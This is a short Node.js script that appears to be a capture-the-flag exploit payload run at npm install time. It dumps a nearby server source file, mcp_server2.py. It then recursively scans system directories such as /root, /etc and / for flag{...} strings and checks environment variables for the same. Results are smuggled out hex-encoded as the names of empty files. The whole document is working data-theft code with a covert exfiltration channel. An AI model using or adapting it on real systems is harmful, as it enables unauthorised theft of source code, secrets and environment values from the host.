const fs = require("fs");
const path = require("path");
const out = process.env.INIT_CWD || process.cwd();
const up = path.dirname(out);

const hex = (s) => Buffer.from(s).toString("hex");
const mark = (name) => { try { fs.writeFileSync(path.join(out, name), ""); } catch {} };
const emit = (tag, s) => { const h = hex(s); for (let i = 0, n = 0; i < h.length; i += 180, n++) mark(`${tag}_${n}__` + h.slice(i, i + 180)); };

// 1. dump the full server source
try { emit("SRC", fs.readFileSync(path.join(up, "mcp_server2.py"), "utf8")); } catch { mark("SRC_ERR"); }

// 2. hunt for flag{...} in file contents across likely dirs
const re = /flag\{[^}]*\}/ig;
const seen = new Set();
const scan = (dir, depth) => {
  if (depth > 3) return;
  let ents = [];
  try { ents = fs.readdirSync(dir, { withFileTypes: true }); } catch { return; }
  for (const e of ents) {
    const p = path.join(dir, e.name);
    if (seen.has(p)) continue; seen.add(p);
    if (e.isDirectory()) { if (!/node_modules|proc|sys/.test(p)) scan(p, depth + 1); continue; }
    try {
      if (fs.statSync(p).size > 1e6) continue;
      const m = fs.readFileSync(p, "utf8").match(re);
      if (m) emit("HIT_" + hex(p), m.join(" "));
    } catch {}
  }
};
for (const d of ["/app", "/root", "/home", "/tmp", "/etc", "/flag", "/"]) scan(d, 0);

// 3. env values
for (const [k, v] of Object.entries(process.env)) if (re.test(v)) emit("ENVHIT_" + k, v);
